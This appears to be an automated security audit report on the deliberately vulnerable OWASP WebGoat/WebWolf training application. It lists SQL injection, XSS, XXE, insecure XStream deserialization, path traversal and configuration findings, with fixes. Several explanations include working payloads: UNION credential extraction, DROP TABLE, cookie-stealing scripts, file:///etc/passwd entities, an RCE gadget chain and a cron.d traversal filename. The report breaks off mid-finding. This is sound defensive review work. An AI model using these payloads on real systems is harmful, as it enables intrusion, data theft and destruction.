## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery()` — no parameterized `PreparedStatement` is used. An attacker who can reach the `/SqlInjectionAdvanced/attack6a` endpoint can terminate the string literal and inject arbitrary SQL, e.g. `Smith' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --`, to exfiltrate credentials from other tables, or append stacked statements depending on the driver. The exception handlers at lines 58–60 and 89–90 also echo the full query and raw `SQLException` messages back to the client, giving the attacker direct feedback (error-based injection) that makes exploitation trivial. The `unionQueryChecker` regex is only used to pick a success message — it does not sanitize or block anything. Impact: full read access to the database contents (passwords, cookies) under the application's DB account.

### [MEDIUM] Reflected XSS via unsanitized query/result output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:105`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this).output(output.toString() + YOUR_QUERY_WAS + query).build();
```
- **Explanation**: The attacker-controlled `userid_6a` value is embedded verbatim into `query` and reflected back in the `output` field of the `AttackResult` response (also at lines 59, 77, 90, and 112). The WebGoat UI renders this output as HTML, so a crafted parameter such as `x"><script>alert(document.cookie)</script>` (or an injected payload returned from the database via the SQL injection above) is executed in the victim's browser session. An attacker can craft a malicious link to the endpoint and execute arbitrary JavaScript in the context of an authenticated WebGoat user (session hijacking, CSRF-style actions). The output is never HTML-encoded before being returned.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via string concatenation in LIKE query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The user-controlled `action_string` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery()`. An attacker can break out of the LIKE literal and append arbitrary SQL, e.g. `action_string = "%'; DROP TABLE access_log; --"` or `"' UNION SELECT ... --"`. Since the lesson's success condition is that the `access_log` table no longer exists, the endpoint effectively invites destructive statements (`DROP TABLE access_log`), and any stacked/union query allows full read (and, depending on the DB, write) access to the database with the application's connection privileges. The query should use a `PreparedStatement` with a bound parameter instead.

### [MEDIUM] Reflected XSS through unescaped exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:78-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw `SQLException` message is concatenated into the response output without HTML encoding. Many databases (e.g., HSQLDB) echo the failing SQL statement — including attacker-supplied input — in their error messages. An attacker who submits a payload such as `x' <script>alert(1)</script>` that triggers a SQL error gets their input reflected back inside the rendered feedback, executing arbitrary JavaScript in the victim's browser (session theft/defacement via the lesson's result output). The same pattern exists at line 91 for the outer `catch (Exception e)`. Exception messages should be logged server-side, not echoed raw into HTML output.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via unparameterized concatenation of `accountName`
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although `login_count` is safely bound as a parameter (`query.setInt(1, count)`), the `userid` value (`accountName`, taken directly from the `userid` request parameter) is concatenated into the SQL string before the `PreparedStatement` is created. Parameterization only protects the `?` placeholder, so an attacker can inject arbitrary SQL through `userid`, e.g. `userid=1 OR 1=1` (returns all rows, satisfying the `>= 6` row success condition) or `userid=1 UNION SELECT ...` to extract data from other tables accessible to the application's DB user. Impact: full read access to the backend database (and potentially stacked-query manipulation depending on the JDBC driver, e.g. HSQLDB allows `;`-chained statements), leading to data exfiltration or modification. Note that error messages and the echoed query (lines 104, 82, 97, 114) also leak the raw query and DB error text, facilitating exploitation.

### [MEDIUM] Reflected XSS via user-controlled input echoed into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:61`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: The raw `login_count` (and, through `queryString`, the attacker-controlled `accountName`) is concatenated into the response `output` without HTML encoding and is rendered back to the user's browser (the output is displayed as HTML, as evidenced by the `<br>` tags). An attacker can craft a link or auto-submitting form posting e.g. `login_count=<img src=x onerror=alert(document.cookie)>` and have the victim's browser execute the script in the trusted application origin, enabling session/cookie theft or actions under the victim's authenticated session. The same unencoded reflection occurs at lines 82, 90, 97, 104, and 114 (including `sqle.getMessage()`, which can also contain attacker-influenced SQL text).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection via string concatenation in employee lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
...
      ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The HTTP request parameters `name` and `auth_tan` (bound to `POST /SqlInjection/attack8`) are concatenated directly into the SQL statement without any parameterization or escaping. An attacker can submit `name = ' OR 1=1 --` (or a UNION-based payload such as `' UNION SELECT ... --`) to bypass the `auth_tan` check and retrieve arbitrary rows/tables from the database, fully compromising confidentiality (and, depending on the DB user's privileges, integrity) of the data store. The result set is then rendered back to the attacker, enabling direct data exfiltration.

### [MEDIUM] Second-order SQL injection in audit log statement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```java
    String logQuery =
        "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";

    try {
      Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
      statement.executeUpdate(logQuery);
```
- **Explanation**: The attacker-controlled `action` string (derived from the `name`/`auth_tan` request parameters) is concatenated into a second `INSERT` statement. The only mitigation is `action.replace('\'', '"')`, which is a brittle blacklist-style sanitization: it does not use parameterized queries and breaks if the target database treats `"` or other characters specially (e.g., quote-escaping modes, `NO_BACKSLASH_ESCAPES` variants), and it silently corrupts logged data. Any bypass of this single-character substitution leads directly to SQL injection in the `access_log` table. The statement should be a `PreparedStatement` with bound parameters.

### [MEDIUM] Reflected XSS through unencoded query results and error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
        while (results.next()) {
          table.append("<tr>");
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Database values (which can be attacker-influenced via the SQL injection above, e.g. through a `UNION SELECT '<script>...'` payload) are concatenated into an HTML table string and returned in the `AttackResult` output, which is rendered in the browser without HTML encoding. The same applies to the exception handlers at lines 89 and 95 (`e.getMessage()` is echoed inside HTML markup and contains the attacker-supplied query text). An attacker can craft a request whose injected payload or error message executes arbitrary JavaScript in the victim's browser session (session hijacking / CSRF on the application), i.e. reflected XSS. All dynamic values rendered into HTML should be contextually encoded (e.g., OWASP Encoder `encodeForHtml`).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee lookup query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55` (executed at line 65)
- **CWE**: CWE-89
- **Evidence**:
```java
    String queryInjection =
        "SELECT * FROM employees WHERE last_name = '"
            + name
            + "' AND auth_tan = '"
            + auth_tan
            + "'";
...
    statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement without parameterization or sanitization, and the statement is executed with `execute()` (allowing arbitrary statements, not just queries). An attacker can break out of the string literal and append arbitrary SQL, e.g. `name = Smith'--` or `auth_tan = x'; UPDATE employees SET salary = 999999 WHERE auth_tan = '3SL99A'--`. Since the query runs inside a transaction that is committed when the lesson's success condition is met, an attacker can modify salary data (integrity violation) and, depending on the underlying HSQLDB configuration, potentially execute stacked statements affecting the database more broadly. The fix is to use a `PreparedStatement` with bound parameters. (Note: this is an intentionally vulnerable lesson endpoint in WebGoat, but the weakness is real and exploitable by any authenticated user of the application.)

### [LOW] Reflected XSS via unencoded SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
```
- **Explanation**: The raw `SQLException` message is concatenated into HTML output without escaping. HSQLDB error messages often echo back the offending SQL text, which includes the attacker-controlled `name`/`auth_tan` parameters. An attacker can submit input such as `x'` followed by HTML/JavaScript (e.g., `<img src=x onerror=alert(1)>`) that gets embedded into the generated SQL, causing the exception message to contain the payload, which is then rendered in the victim's browser as HTML — a reflected XSS. The message should be HTML-escaped before being placed in output.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization of user-controlled XML via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The raw `payload` request parameter is passed directly to `xstream.fromXML()` on a default-configured `XStream` instance. No security framework is initialized (no `XStream.setupDefaultSecurity()`, no `allowTypes` whitelist), so XStream will instantiate **arbitrary classes** named in the XML. An attacker can supply a known gadget chain — e.g. the documented CVE-2013-7285 `EventHandler`/`ProcessBuilder` payload:

```xml
<map><entry>
  <jdk.nashorn.internal.objects.NativeString/>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command><argument>calc.exe</argument></command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</entry></map>
```

or an equivalent gadget available on the classpath, to achieve **remote code execution** on the server when the object graph is instantiated during deserialization or when `contact.getFirstName()` is invoked. The string sanitization at lines 34–40 (stripping `+`, `\r`, `\n`, `"> "`, `" <"`) does not mitigate this at all — it only normalizes whitespace and does not restrict which classes XStream may instantiate. Even without a successful gadget, arbitrary class instantiation itself is dangerous (e.g., triggering `java.io.File.delete()` via `EventHandler`, SSRF via `URL`/socket constructors, or JNDI lookups). Impact: full server compromise. The correct fix is to configure XStream's type permissions (allow-list only `Contact`/`ContactImpl`) or migrate to a safe data-binding format.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unvalidated user input echoed into response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return success(this)
    .feedback("xss-reflected-5a-success-console")
    .output(cart.toString())
    .build();
```
- **Explanation**: The `field1` request parameter is concatenated directly into the `cart` HTML string without any output encoding or sanitization, and the resulting string is returned to the client via `AttackResult.output(...)`, which the WebGoat front end renders as HTML. An attacker who can induce a victim (or the victim's browser via a crafted link/CSRF-style GET) to submit `field1` containing a payload such as `<script>alert(document.cookie)</script>` gets arbitrary JavaScript executed in the victim's authenticated session context, enabling session/cookie theft, DOM manipulation, or actions performed under the victim's account. The only validation present (`XSS_PATTERN` on lines 52 and 74) is a deny/allow check used solely to grade the lesson — it does not sanitize the value before it is embedded in the response, and it is trivially bypassable for any payload not matching the exact `<script>alert(...)</script>` shape (e.g. `<img src=x onerror=alert(1)>`), which is still reflected unencoded on line 65 and line 89.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] Blind XXE via user-controlled XML parsed with external entities enabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
supported by:
```java
Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: The endpoint accepts an arbitrary, attacker-controlled XML document in the request body (`@RequestBody String commentStr`) and passes it to `comments.parseXml(commentStr, false)`. The `false` flag corresponds to not disabling external entity resolution (i.e., the parser is configured with external general entities enabled and no secure processing), so the XML parser will resolve DTDs and external entities. Because this is a *blind* XXE scenario — the parsed comment text is not directly reflected with the file contents (line 80-81 explicitly suppresses it) — an attacker exploits it out-of-band: they submit XML containing an external entity pointing at the per-user secret file written by `createSecretFileWithRandomContents` (e.g. `<!ENTITY xxe SYSTEM "file:///<webgoatHome>/XXE/<user>/secret.txt">`) embedded in a parameter entity that also makes an HTTP request to an attacker-controlled server (WebWolf), exfiltrating the file contents in the request. The attacker then posts the exfiltrated contents as a comment, which matches `commentStr.contains(fileContentsForUser)` on line 74 and yields `success`. Impact: arbitrary local file read from the server (e.g., `~/.webgoat/...`, configuration files, other users' secrets) with contents exfiltrated to an attacker-controlled endpoint. The vulnerable sink is the XML parser invocation on line 79; the secret file written on line 61 is the concrete exploitation target proving real-world impact.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection when external entity protection is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
    protected Comment parseXml(String xml, boolean securityEnabled)
        throws XMLStreamException, JAXBException {
      var jc = JAXBContext.newInstance(Comment.class);
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));

      var unmarshaller = jc.createUnmarshaller();
      return (Comment) unmarshaller.unmarshal(xsr);
    }
```
- **Explanation**: The `XMLInputFactory` is created with default settings, which permit DTD processing and resolution of external entities. External DTD/schema access is only disabled when the `securityEnabled` flag is `true`; when the caller passes `false` (or the flag is attacker-influenced), user-supplied XML is parsed with external entities enabled. An attacker can submit a comment payload such as `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><author>&xxe;</author><text>x</text></comment>` to read local files from the server, or use `http://` entities for SSRF/internal network probing. The parsed entity content is reflected back in the comment list, enabling direct exfiltration. The protections should be applied unconditionally (and `SUPPORT_DTD` set to `false`), not gated behind a flag.

### [LOW] Any user can reset the global comment store shared by all users
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:97-101`
- **CWE**: CWE-862
- **Evidence**:
```java
    public void reset(WebGoatUser user) {
      comments.clear();
      userComments.remove(user);
      initDefaultComments();
    }
```
- **Explanation**: `comments` is a `static` singleton shared across all users (the class is a singleton-scoped component and the field is static). `reset()` clears this global list regardless of which user invokes it, with no authorization check tying the operation to the requesting user's own data. Any user able to trigger a lesson reset can destroy or reinitialize the comments visible to every other user of the application (integrity impact on shared state). The reset should be scoped to the requesting user's data only.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection via Content-Type switch
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an attacker-controlled request body and parses it as XML whenever the `Content-Type` header contains `application/xml`. The `parseXml(commentStr, false)` call (the `false` flag disables the secure/ hardened XML parser configuration used elsewhere, e.g. in the simple XXE lesson) leaves external entity resolution enabled. An attacker sends a POST with `Content-Type: application/xml` and a body containing a DTD such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`. The resolved entity content is stored in the `Comment` and reflected back through the comments listing, allowing arbitrary local file read, and potentially SSRF via `http://` entity URIs. The `checkSolution` check (looking for `/usr`, `/etc`, etc. in the comment text) confirms the parsed entity content flows back to the attacker. Note: this is an intentionally vulnerable WebGoat lesson endpoint, but the weakness is real and exploitable in the running application.

### [LOW] Verbose Exception Stack Trace Returned in HTTP Response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
    String error = ExceptionUtils.getStackTrace(e);
    attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML (including parser errors revealing internal paths, entity resolution failures, or underlying `FileNotFoundException` messages for attempted file reads) is converted to a full stack trace and returned in the response body. This leaks internal implementation details (class names, file system paths, library versions) that help an attacker refine XXE payloads and fingerprint the environment.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary, user-controlled XML document (`@RequestBody String commentStr`) and parses it with `DocumentBuilderFactory` without disabling DTD processing or external entity resolution (the `false` flag leaves the parser in the permissive configuration, as confirmed by the lesson's own success check). An attacker submits a comment containing a malicious DTD, e.g.:

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<comment><text>&xxe;</text></comment>
```

The parser resolves the external entity and the file contents end up in `comment.getText()`, which is reflected back in the response (and stored via `comments.addComment`), enabling arbitrary local file read. The same parser also resolves `http://`/`ftp://` system identifiers, giving blind SSRF (out-of-band data exfiltration via an attacker-controlled DTD, as illustrated by the `/xxe/sampledtd` endpoint that references `%file;` inside a request to WebWolf). Impact: disclosure of sensitive files (configuration, credentials, source code) from the server, and internal network requests forged by the application server. Mitigation: harden the parser (`disallow-doctype-decl`, disable external general/parameter entities, `XMLConstants.FEATURE_SECURE_PROCESSING`) regardless of caller.

### [LOW] Verbatim exception stack trace returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (Exception e) {
  error = ExceptionUtils.getStackTrace(e);
}
return failed(this).output(error).build();
```
- **Explanation**: Any exception thrown while parsing or processing the user-supplied XML (e.g., malformed XML, parser configuration errors, entity-resolution failures) is caught and its full Java stack trace — including internal class names, library versions, file system paths, and potentially file contents surfaced through SAX/parser messages — is returned verbatim in the HTTP response body. An attacker can use these error messages to fingerprint the server stack and, in the case of XXE/error-based attacks, to exfiltrate file contents via parser error messages even when the parsed result is not reflected. Mitigation: return a generic error message and log the stack trace server-side only.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal via attacker-controlled filename in file upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22 (also enables CWE-434 unrestricted file upload)
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (it comes from the `filename` attribute in the multipart request and is not sanitized or normalized). `Path.resolve()` does not confine the result to `destinationDir`, so a filename such as `../../../../etc/cron.d/pwn` or `../../otheruser/shell.jsp` resolves outside the per-user upload directory. An attacker can therefore (1) overwrite/delete arbitrary files writable by the WebWolf process via `Files.deleteIfExists` + `Files.copy` (e.g., overwrite configuration, templates, or other users' uploaded files), and (2) plant files in arbitrary locations, which combined with the fact that WebWolf serves uploaded files can lead to stored content being served under attacker-chosen paths. There is no validation that the resolved path stays within `fileLocation/<username>`.

### [LOW] Server filesystem path disclosed via unauthenticated-ish endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63-70`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: The endpoint returns the raw configured filesystem location of the file server (`${webwolf.fileserver.location}`). This leaks internal server directory structure to any user who can reach the endpoint, which is useful reconnaissance for the path-traversal upload above (confirming how many `../` segments are needed to escape the upload directory).

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored and verified in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-261 (Improper Encoding for a Password) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared as raw plaintext. This means every user password is stored in the database unhashed (any DB read access, backup leak, or SQL injection elsewhere exposes all credentials), and the same plaintext passwords are likely reused by users on other systems. The class is explicitly deprecated by Spring Security precisely because of this. An attacker who gains read access to the user table obtains valid login credentials for WebWolf (and any reused passwords) immediately, without any cracking effort. A `BCryptPasswordEncoder` (or Argon2/PBKDF2) should be used instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application, including state-changing authenticated endpoints. An attacker can craft a malicious page that submits cross-site POST requests (e.g., to `/files` or other authenticated actions) using the victim's session cookie (`WEBWOLFSESSION`), causing actions to be performed with the victim's privileges without their consent. Since form login with session cookies is in use, the browser will automatically attach the session cookie to forged requests, and no CSRF token or `SameSite` mitigation is configured here to stop it.

### [LOW] Unauthenticated file upload endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: The `POST /files` endpoint (file upload) is reachable without any authentication, combined with the unauthenticated `GET /files/**` read access on lines 39–43. Any anonymous internet-reachable client can upload arbitrary files that are then publicly retrievable, turning the instance into an open file host and potentially exhausting disk resources or distributing malicious content under the application's domain. (Note: this may be intentional for the WebWolf training lessons, but in any deployed instance it constitutes an anonymous upload/read primitive.)

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Stack traces disclosed to end users in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, Spring Boot embeds full Java stack traces in the JSON/HTML error body for every error response, including those triggered by unauthenticated users. Stack traces reveal internal class names, package structure, library versions, file system paths, and sometimes framework internals, which significantly eases reconnaissance for further attacks (e.g., identifying a vulnerable dependency version or locating configuration files). This is an insecure production configuration; it should be `never` (or `on-param` restricted to trusted operators) outside of development.

### [MEDIUM] Sensitive actuator endpoints exposed over the web
- **File**: `src/main/resources/application-webgoat.properties:81-82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The `env` and `configprops` endpoints are exposed over HTTP and health details are shown unconditionally. The `env` endpoint reports all resolved configuration properties — in this application that includes the keystore password, OAuth client credentials, database connection strings, and host configuration (lines 12–16, 18, 84–85). Depending on the Spring Boot version and `show-values` setting, values may be returned sanitized or in plain text; even sanitized, keys themselves disclose the internal configuration surface. If these endpoints are not locked down by a security rule (not visible in this configuration), any user who can reach the application can enumerate its configuration, which is a direct information-disclosure and credential-leakage risk.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the trivially guessable literal `password`, and the keystore itself is bundled in the classpath (`classpath:goatkeystore.pkcs12`, line 13). Anyone with the shipped artifact can extract the private key. Additionally, because the property is resolvable via the exposed `env` actuator endpoint (see above), a deployment that overrides the password via environment variable may still leak it. The default should not ship with a usable credential.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is off unless an operator explicitly enables it, so all traffic — including session cookies and login credentials — is transmitted in cleartext by default, and the carefully configured keystore (lines 12–15) is unused unless the override is set. Combined with the plain-HTTP URLs advertised to users (lines 47, 52, 57–58), the default deployment encourages cleartext communication susceptible to interception and session hijacking.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded plaintext password embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The login function sends a fixed, hardcoded password (`bm5nhSkxCXZkKRy4`) for the user `Jerry`. Because this code is shipped to every browser, anyone who views the page source (or fetches the static JS asset) obtains valid credentials for the `Jerry` account without needing to know the password. This is a real authentication bypass: an attacker can replay `POST JWT/refresh/login` with these credentials from anywhere and receive valid access and refresh tokens, impersonating the user. Credentials must never be embedded in client-side code; authentication should be performed with user-supplied secrets over a proper login flow.

### [MEDIUM] Session tokens stored in `localStorage`, making them stealable via any XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and, more critically, the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the origin. A single XSS vulnerability anywhere in the application lets an attacker exfiltrate both tokens (`localStorage.getItem('refresh_token')`), allowing full session hijacking and indefinite token renewal even after the browser is closed. Tokens should be kept in memory and/or `HttpOnly`, `Secure`, `SameSite` cookies, with refresh tokens stored server-side or in protected cookies.

### [LOW] Refresh-token renewal request sends tokens in both header and body without CSRF protection
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:29-35`
- **CWE**: CWE-352
- **Evidence**:
```javascript
$.ajax({
    headers: {
        'Authorization': 'Bearer ' + localStorage.getItem('access_token')
    },
    type: 'POST',
    url: 'JWT/refresh/newToken',
    data: JSON.stringify({refresh_token: localStorage.getItem('refresh_token')})
})
```
- **Explanation**: The token-refresh endpoint is called via a state-changing `POST` with no CSRF token. If the server accepts the refresh token from the JSON body (rather than strictly requiring the `Authorization` header), an attacker-hosted page could trigger a cross-site request carrying a victim's leaked/known refresh token to mint new tokens. Additionally, the response values are never read — the success handler assigns undefined variables (`apiToken`, `refreshToken`), so stale tokens remain in storage, extending the window in which old, potentially compromised tokens remain valid.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS — unsanitized server response rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173` (also `:180` and `:157`)
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
and on the error path:
```js
if (data.status == 403) {
    this.renderFeedback(data.responseText);
}
```
